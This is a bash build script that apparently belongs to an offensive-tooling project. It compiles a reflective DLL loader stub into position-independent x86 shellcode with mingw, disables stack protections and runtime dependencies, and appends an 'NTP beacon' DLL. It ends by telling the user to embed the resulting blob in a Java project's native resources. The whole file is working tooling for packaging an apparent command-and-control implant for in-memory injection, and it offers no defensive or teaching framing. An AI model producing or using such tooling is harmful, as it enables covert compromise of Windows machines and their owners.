#!/bin/bash
# Build the x86 reflective DLL loader stub as PIC shellcode,
# then append the NTP DLL bytes.
set -e

DIR="$(cd "$(dirname "$0")" && pwd)"
SRC="$DIR/src/rdll_stub.c"
DLL="$DIR/ntp_beacon_win_x86.dll"
OUT="$DIR/ntp_shellcode_x86.bin"

CC=i686-w64-mingw32-gcc
LD=i686-w64-mingw32-ld
OBJCOPY=i686-w64-mingw32-objcopy
OBJDUMP=i686-w64-mingw32-objdump

echo "[*] Compiling reflective DLL loader stub..."

# Compile to object file — PIC, no CRT, everything on stack
$CC -std=c11 -Os -c \
    -D_WIN32_WINNT=0x0601 -DWIN32_LEAN_AND_MEAN \
    -Wall -Wno-unused-function -Wno-unknown-pragmas \
    -fno-stack-protector -fno-asynchronous-unwind-tables \
    -fno-ident -fno-exceptions -fno-jump-tables \
    -fno-stack-check -fno-pie -ffunction-sections \
    -mno-stack-arg-probe \
    -o "$DIR/rdll_stub.o" "$SRC"

# Check for absolute relocations that would break PIC
echo "[*] Checking for problematic relocations..."
$OBJDUMP -r "$DIR/rdll_stub.o" 2>&1 | grep -v "^$" | head -20

# Link to flat binary using linker script
echo "[*] Linking to flat binary..."
$LD -T "$DIR/stub.ld" -o "$DIR/rdll_stub.bin" "$DIR/rdll_stub.o" 2>&1 || {
    echo "[-] LD failed, trying objcopy approach..."
    # Fallback: link as PE then extract .text
    $CC -nostdlib -nostartfiles \
        -Wl,-e,_rdll_entry,--no-seh,-s \
        -static-libgcc \
        -o "$DIR/rdll_stub.exe" "$DIR/rdll_stub.o" 2>&1
    $OBJCOPY -O binary -j .text "$DIR/rdll_stub.exe" "$DIR/rdll_stub.bin"
    rm -f "$DIR/rdll_stub.exe"
}

STUB_SIZE=$(stat -c%s "$DIR/rdll_stub.bin")
DLL_SIZE=$(stat -c%s "$DLL")
echo "[*] Stub size: $STUB_SIZE bytes"
echo "[*] DLL size: $DLL_SIZE bytes"

# Concatenate: stub + DLL bytes
cat "$DIR/rdll_stub.bin" "$DLL" > "$OUT"

TOTAL=$(stat -c%s "$OUT")
echo "[*] Total shellcode: $TOTAL bytes"
echo "[+] Output: $OUT"

# Disassemble first 50 instructions to verify
echo ""
echo "[*] First instructions of stub:"
xxd -l 64 "$DIR/rdll_stub.bin"

# Cleanup
rm -f "$DIR/rdll_stub.o" "$DIR/rdll_stub.bin"

echo "[+] Done. Copy $OUT to src/main/resources/native/"
